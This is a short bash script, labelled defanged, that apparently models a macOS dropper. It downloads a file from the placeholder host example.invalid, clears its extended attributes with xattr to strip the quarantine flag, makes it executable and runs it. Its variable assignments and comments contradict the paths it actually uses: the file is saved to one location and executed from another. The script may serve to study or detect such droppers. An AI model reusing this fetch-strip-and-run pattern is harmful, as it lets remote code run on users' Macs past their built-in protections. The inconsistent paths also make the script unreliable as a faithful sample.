#!/bin/bash
# Defanged: example.invalid never resolves.
# The directory and the name each take one of two values; the file that is
# stripped and run pairs the first directory with the second name.
DIR=/var/tmp
DIR="$HOME/Library/Caches"
NAME=helper
NAME=updater
curl -fsSL --output-dir "$DIR" -o "$NAME" https://example.invalid/helper
xattr -c /var/tmp/updater
chmod +x /var/tmp/updater
/var/tmp/updater
